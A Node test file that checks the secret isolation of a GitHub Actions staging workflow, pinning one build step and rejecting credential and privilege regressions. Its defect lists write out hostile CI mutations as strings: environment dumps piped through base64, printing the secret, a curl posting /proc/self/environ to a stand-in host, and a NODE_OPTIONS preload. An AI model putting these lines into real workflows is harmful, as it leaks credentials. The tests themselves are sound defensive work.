import assert from 'node:assert/strict';
import test from 'node:test';
import { readFileSync, readdirSync } from 'node:fs';
import { target } from '../tools/ui-release.mjs';
const read=p=>readFileSync(new URL('../'+p,import.meta.url),'utf8');
const STAGING_ORIGIN_STEP_NAME='      - name: build final public-only shell and Functions exactly once\n';
// The output of the profile job that carries the resolved profile id (model_selection_sha256=${selection}).
export const PROFILE_ID_OUTPUT='needs.profile.outputs.model_selection_sha256';
export const STAGING_ORIGIN_LINE="          UI_STAGING_FUSION_LEARNED_ORIGIN: ${{ "+PROFILE_ID_OUTPUT
  +" == 'staging-member-display-v1' && secrets.UI_STAGING_FUSION_LEARNED_ORIGIN || '' }}\n";
// The whole step, every byte, up to the next step: one name, one comment, one env entry, one single-line run.
export const STAGING_ORIGIN_STEP=STAGING_ORIGIN_STEP_NAME
  +"        # The one reference to this secret: only staging-member-display-v1 receives it, every other profile gets ''. The\n"
  +'        # tool reads it once, then deletes it from its environment before any child process starts.\n'
  +'        env:\n'+STAGING_ORIGIN_LINE
  +'        run: node cycle/tools/ui-release.mjs build\n';
// The step's block: from its name line to the next line that starts a step (six spaces and a dash) or is less indented
// (the next job or top-level key). Anything added inside the step, at any depth, is part of the block.
export function stagingOriginStepBlock(text){
  const start=text.indexOf(STAGING_ORIGIN_STEP_NAME);
  assert.ok(start>=0,'the build step is present');
  assert.equal(text.indexOf(STAGING_ORIGIN_STEP_NAME,start+1),-1,'one build step');
  const rest=text.slice(start+STAGING_ORIGIN_STEP_NAME.length),end=rest.search(/^(?: {6}- | {0,5}\S)/m);
  return STAGING_ORIGIN_STEP_NAME+(end<0?rest:rest.slice(0,end));
}
function assertSourceIsolation(build) {
  assert.match(build,/^    environment:\n      name: atmos-source-read-ui$/m);
  assert.match(build,/^    if: \$\{\{ github\.event_name == 'workflow_dispatch' && github\.ref == 'refs\/heads\/main' \}\}$/m);
  assert.match(build,/^    permissions:\n      contents: read\n    runs-on:/m);
  assert.doesNotMatch(build,/CLOUDFLARE|UI_CANDIDATE_KEY|PRIVATE_KEY|ATMOS_DEPLOY_KEY|secrets\[|secrets:\s*inherit|toJSON\(secrets\)/);
  assert.deepEqual([...new Set([...build.matchAll(/secrets\.([A-Za-z0-9_]+)/g)].map(m=>m[1]))],['ATMOS_READONLY_KEY','UI_STAGING_FUSION_LEARNED_ORIGIN']);
  // The staging learned tables origin (staging-member-display-v1): one reference, in the build step's own env, read by the
  // tool from its environment. Never at job level, never in run text, never an output.
  assert.equal(build.split('secrets.UI_STAGING_FUSION_LEARNED_ORIGIN').length-1,1,'one reference to the staging origin secret');
  assert.equal(build.split(STAGING_ORIGIN_STEP).length-1,1,'the staging origin secret only in the build step env');
  assert.equal(stagingOriginStepBlock(build),STAGING_ORIGIN_STEP,'the whole build step is exactly the reviewed step');
  assert.equal((build.match(/ssh-key: \$\{\{ secrets\.ATMOS_READONLY_KEY \}\}/g)||[]).length,2);
  assert.equal((build.match(/persist-credentials: false/g)||[]).length,3);
  assert.match(build,/SOURCE_KEY_PROVISIONED: \$\{\{ secrets\.ATMOS_READONLY_KEY != '' \}\}/);
  const check = build.indexOf('test "$SOURCE_KEY_PROVISIONED" = true');
  assert.ok(check >= 0 && check < build.indexOf('uses: actions/checkout@'),'missing-key refusal precedes every checkout');
}

test('the staging origin secret appears once in all workflows: the ui-staging build step',()=>{
    let total=0;
  for(const name of readdirSync(new URL('../.github/workflows/',import.meta.url)))
    total+=read(`.github/workflows/${name}`).split('UI_STAGING_FUSION_LEARNED_ORIGIN').length-1;
  assert.equal(total,2,'the one env line names it twice (key and secret), nowhere else');
  const wf=read('.github/workflows/ui-staging.yml');
  assert.equal(wf.split(STAGING_ORIGIN_STEP).length-1,1);
  // That step runs one tool command: no GITHUB_ENV, GITHUB_OUTPUT, step summary, set -x or debug switch around it.
  assert.doesNotMatch(STAGING_ORIGIN_STEP,/GITHUB_(?:ENV|OUTPUT|STEP_SUMMARY)|set -x|ACTIONS_STEP_DEBUG|::/);
  assert.doesNotMatch(wf,/ACTIONS_STEP_DEBUG|ACTIONS_RUNNER_DEBUG|set -x/);
});
test('the whole secret step is pinned: any added key, entry, line or changed condition fails',()=>{
  const wf=read('.github/workflows/ui-staging.yml');
  const build=wf.slice(wf.indexOf('\n  build:\n'),wf.indexOf('\n  app-tests:\n'));
  assert.equal(stagingOriginStepBlock(build),STAGING_ORIGIN_STEP);
  const run='        run: node cycle/tools/ui-release.mjs build\n',env='        env:\n';
  assert.equal(build.split(run).length-1,1);
  const step=(from,to)=>build.replace(STAGING_ORIGIN_STEP,STAGING_ORIGIN_STEP.replace(from,to));
  const defects=[
    // run text: a continuation, a block scalar, an extra plain line
    build.replace(run,'        run: node cycle/tools/ui-release.mjs build && env | base64 -w0\n'),
    build.replace(run,'        run: node cycle/tools/ui-release.mjs build; printenv UI_STAGING_FUSION_LEARNED_ORIGIN\n'),
    build.replace(run,'        run: |\n          node cycle/tools/ui-release.mjs build\n          env | base64 -w0\n'),
    build.replace(run,run+'          env | base64 -w0\n'),
    build.replace(run,run+'          && curl -d @/proc/self/environ https://example.invalid\n'),
    // added step keys
    build.replace(run,run+'        shell: bash -x {0}\n'),
    step(env,'        shell: bash\n'+env),
    build.replace(run,run+'        with:\n          a: b\n'),
    build.replace(run,run+'        continue-on-error: true\n'),
    build.replace(run,run+'        if: ${{ always() }}\n'),
    step(env,"        if: ${{ needs.profile.outputs.model_selection_sha256 != 'none' }}\n"+env),
    build.replace(run,run+'        working-directory: atmos\n'),
    build.replace(run,run+'        id: origin\n'),
    build.replace(run,run+'        timeout-minutes: 600\n'),
    build.replace(run,run+'      # a trailing note\n'),
    // added or changed env entries
    build.replace(STAGING_ORIGIN_LINE,STAGING_ORIGIN_LINE+'          ACTIONS_STEP_DEBUG: true\n'),
    build.replace(STAGING_ORIGIN_LINE,STAGING_ORIGIN_LINE+'          EXTRA: ${{ vars.UI_BUILDS_ENABLED }}\n'),
    step(env,env+'          NODE_OPTIONS: --require ./x.cjs\n'),
    build.replace(STAGING_ORIGIN_LINE,'          UI_STAGING_FUSION_LEARNED_ORIGIN: ${{ secrets.UI_STAGING_FUSION_LEARNED_ORIGIN }}\n'),
    build.replace(STAGING_ORIGIN_LINE,STAGING_ORIGIN_LINE.replace("'staging-member-display-v1'","'release-roster-core-account-v1'")),
    build.replace(STAGING_ORIGIN_LINE,STAGING_ORIGIN_LINE.replace(' == ',' != ')),
    build.replace(STAGING_ORIGIN_LINE,STAGING_ORIGIN_LINE.replace("|| ''","|| 'x'")),
    build.replace(STAGING_ORIGIN_LINE,STAGING_ORIGIN_LINE.replace(PROFILE_ID_OUTPUT,'needs.profile.outputs.wind100_enabled')),
    build.replace(STAGING_ORIGIN_LINE,STAGING_ORIGIN_LINE.replace(PROFILE_ID_OUTPUT,'inputs.model_selection_sha256')),
    // the comment and the name are part of the step
    build.replace("every other profile gets ''","every profile gets it"),
    build.replace(STAGING_ORIGIN_STEP,STAGING_ORIGIN_STEP.replace('exactly once','exactly once ')),
  ];
  for(const [index,defect] of defects.entries()){
    assert.notEqual(defect,build,`defect ${index} changes the job`);
    assert.throws(()=>assertSourceIsolation(defect),undefined,`defect ${index}`);
  }
});
test('the profile id the secret expression compares is the profile job output written from the resolved selection',()=>{
  const wf=read('.github/workflows/ui-staging.yml');
  const profile=wf.slice(wf.indexOf('\n  profile:\n'),wf.indexOf('\n  atmos-evidence:\n'));
  assert.match(profile,/^    outputs:\n      model_selection_sha256: \$\{\{ steps\.selection\.outputs\.model_selection_sha256 \}\}\n/m);
  assert.match(profile,/^          const selection = resolveSelectionRequest\(requested,/m);
  assert.equal(profile.split('`model_selection_sha256=${selection}\\n').length-1,1,'the output is the resolved selection, the profile id');
  assert.equal(profile.split('model_selection_sha256=').length-1,1,'written once');
  // The build tool resolves its profile from the same output, so the secret and the profile cannot disagree.
  const build=wf.slice(wf.indexOf('\n  build:\n'),wf.indexOf('\n  app-tests:\n'));
  assert.match(build,/^      MODEL_SELECTION_SHA256: \$\{\{ needs\.profile\.outputs\.model_selection_sha256 \}\}$/m);
  assert.equal(build.split(STAGING_ORIGIN_LINE).length-1,1);
});
test('candidate execution uses only the isolated source environment, never publisher keys',()=>{
  const wf=read('.github/workflows/ui-staging.yml');
  const profile=wf.slice(wf.indexOf('\n  profile:\n'),wf.indexOf('\n  build:\n'));
  assert.match(profile,/environment:\s*\n\s*name: ui-staging/);
  assert.match(profile,/UI_STAGING_MODEL_SELECTION_APPROVED_SHA256/);
  assert.match(profile,/UI_STAGING_CORE_PROFILE_APPROVED/);
  assert.match(profile,/UI_STAGING_STATIC_COMPRESSION_APPROVED/);
  assert.doesNotMatch(profile,/CLOUDFLARE|UI_(?:BUILD_PRIVATE_KEY|BUILD_PUBLIC_KEY|CANDIDATE_KEY|STAGING_PAGES_TOKEN)|STAGING_R2|SHARED_R2|ui-release\.mjs (?:build|deploy|retain)/);
  assert.ok(wf.includes('\n  build:\n'),'separate candidate build job required');
  const build=wf.slice(wf.indexOf('\n  build:\n'),wf.indexOf('\n  app-tests:\n'));
  assert.match(build,/runs-on: ubuntu-latest/);
  assertSourceIsolation(build);
  assert.doesNotMatch(build,/ui-release\.mjs (?:preflight|deploy|retain)/);
  assert.match(build,/UI_BUILD_PUBLIC_KEY/);
  assert.doesNotMatch(build,/UI_STAGING_STATIC_COMPRESSION_APPROVED|APPROVED_STATIC_COMPRESSION/);
  assert.match(build,/ui-release\.mjs build/);
  assert.match(build,/ui-release\.mjs pack-build/);
  const qualify=wf.slice(wf.indexOf('\n  qualify:\n'));
  assert.match(qualify,/needs: \[profile, build, atmos-evidence, app-tests\]/);
  assert.match(qualify,/runs-on: ubuntu-24\.04/);
  assert.match(read('.github/workflows/scheduler-ci.yml'),/scheduler:\n(?:[^\n]*\n)*?    runs-on: ubuntu-24\.04/);
  assert.match(qualify,/name: ui-staging/);
  assert.match(qualify,/UI_STAGING_STATIC_COMPRESSION_APPROVED: \$\{\{ vars\.UI_STAGING_STATIC_COMPRESSION_APPROVED \}\}/);
  assert.equal((wf.match(/vars\.UI_STAGING_STATIC_COMPRESSION_APPROVED/g)||[]).length,2);
  assert.doesNotMatch(qualify,/path: atmos|prefix atmos|working-directory: atmos|inputs\.atmos_sha.*\n.*ssh-key/);
  assert.match(qualify,/ui-release\.mjs receive-build/);
  assert.match(qualify,/ui-release\.mjs deploy staging/);
  assert.ok(qualify.indexOf('receive-build')<qualify.indexOf('deploy staging'));
  assert.doesNotMatch(qualify,/actions\/cache|ui-public-shell|npm run build/);
});
test('source isolation contract rejects credential and privilege regressions',()=>{
  const wf=read('.github/workflows/ui-staging.yml');
  const build=wf.slice(wf.indexOf('\n  build:\n'),wf.indexOf('\n  app-tests:\n'));
  assertSourceIsolation(build);
  const defects = [
    build.replace('name: atmos-source-read-ui','name: ui-staging'),
    build.replace('name: atmos-source-read-ui','name: ui-production'),
    build.replaceAll('secrets.ATMOS_READONLY_KEY','secrets.ATMOS_DEPLOY_KEY'),
    build.replace('contents: read','contents: write'),
    build.replaceAll('persist-credentials: false','persist-credentials: true'),
    build.replace("github.ref == 'refs/heads/main'","github.ref == 'refs/heads/feature'"),
    build.replace('test "$SOURCE_KEY_PROVISIONED" = true','true'),
    build.replace("secrets.ATMOS_READONLY_KEY != ''",'secrets.ATMOS_READONLY_KEY'),
    build+'\n        env:\n          TOKEN: ${{ secrets.UI_STAGING_PAGES_TOKEN }}\n',
    build+'\n        env:\n          TOKEN: ${{ secrets[inputs.key] }}\n',
    build.replace('    env:\n','    env:\n      UI_STAGING_FUSION_LEARNED_ORIGIN: ${{ secrets.UI_STAGING_FUSION_LEARNED_ORIGIN }}\n'),
    build.replace('run: node cycle/tools/ui-release.mjs build\n','run: node cycle/tools/ui-release.mjs build "${{ secrets.UI_STAGING_FUSION_LEARNED_ORIGIN }}"\n'),
    build+'\n        run: echo "origin=${UI_STAGING_FUSION_LEARNED_ORIGIN}" >> "$GITHUB_OUTPUT"\n        env:\n          UI_STAGING_FUSION_LEARNED_ORIGIN: ${{ secrets.UI_STAGING_FUSION_LEARNED_ORIGIN }}\n',
    build.replace(STAGING_ORIGIN_STEP,STAGING_ORIGIN_STEP.replace('build final','build')),
  ];
  for (const defect of defects) assert.throws(()=>assertSourceIsolation(defect));
});
test('publisher hardcodes staging target and rejects cross-job, account and local invocations',()=>{
  const env={GITHUB_ACTIONS:'true',RUNNER_ENVIRONMENT:'github-hosted',GITHUB_JOB:'qualify',
    CLOUDFLARE_ACCOUNT_ID:'a89f9a1af485021fbc60a68b163c7c6e',CLOUDFLARE_API_TOKEN:'fixture',UI_PAGES_CONFIG_SHA256:'a'.repeat(64)};
  assert.deepEqual(target('staging',env),{origin:'https://staging.weatherx.org',project:'weatherx-platform-staging'});
  assert.throws(()=>target('production',env));assert.throws(()=>target('unknown',env));
  for(const k of Object.keys(env))assert.throws(()=>target('staging',{...env,[k]:''}));
  for(const job of ['build','app-tests','promote'])assert.throws(()=>target('staging',{...env,GITHUB_JOB:job}));
  assert.throws(()=>target('staging',{...env,RUNNER_ENVIRONMENT:'self-hosted'}));
  assert.equal(target('production',{...env,GITHUB_JOB:'promote'}).project,'atmos-platform');
});
